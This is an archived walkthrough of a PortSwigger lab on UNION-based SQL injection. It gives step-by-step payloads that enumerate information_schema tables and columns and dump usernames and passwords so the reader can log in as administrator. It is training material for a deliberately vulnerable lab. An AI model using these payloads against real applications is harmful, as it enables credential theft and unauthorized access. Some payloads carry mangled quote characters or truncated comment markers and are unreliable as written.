# 1.17 Lab

- **Source URL:** https://systemweakness.com/1-17-lab-sql-injection-attack-listing-the-database-contents-on-non-oracle-databases-2023-2026162bf6ef?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240113162534/https://systemweakness.com/1-17-lab-sql-injection-attack-listing-the-database-contents-on-non-oracle-databases-2023-2026162bf6ef
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/4865 (id 4865)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 1.17 Lab: SQL injection attack, listing the database contents on non-Oracle databases | 2023

## This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application’s response so you can use a UNION attack to retrieve data from other tables | Karthikeyan Nagaraj

--

## Description

This lab contains a [SQL injection](https://portswigger.net/web-security/sql-injection) vulnerability in the product category filter. The results from the query are returned in the application’s response so you can use a UNION attack to retrieve data from other tables.

The application has a login function, and the database contains a table that holds usernames and passwords. You need to determine the name of this table and the columns it contains, then retrieve the contents of the table to obtain the username and password of all users.

To solve the lab, log in as the `administrator` user.

## Solution

1. Determine the number of columns that are being returned by the query and which columns contain text data.
2. Verify that the query is returning two columns, both of which contain text, using a payload like the following in the category parameter:
‘+UNION+SELECT+’abc’,’def’ —
3. Use the following payload to retrieve the list of tables in the database:
`‘+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--`
4. Find the name of the table containing user credentials.
5. Use the following payload (replacing the table name’s value) to retrieve the details of the columns in the table:
`‘+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name=’users_VALUE’--`
6. Find the names of the columns containing usernames and passwords.
7. Use the following payload (replacing the table and column names) to retrieve the usernames and passwords for all users:
`‘+UNION+SELECT+username_VALUE,+password_VALUE+FROM+users_abcdef-`
8. Find the password for the administrator user, and use it to log in, to solve the lab.

YouTube Channel for Cybersecurity Lab’s Poc and Write-ups

Telegram Channel for Free Ethical Hacking Dumps

Thank you for Reading!

Happy Hacking \~

`Author: Karthikeyan Nagaraj ~ Cyberw1ng`
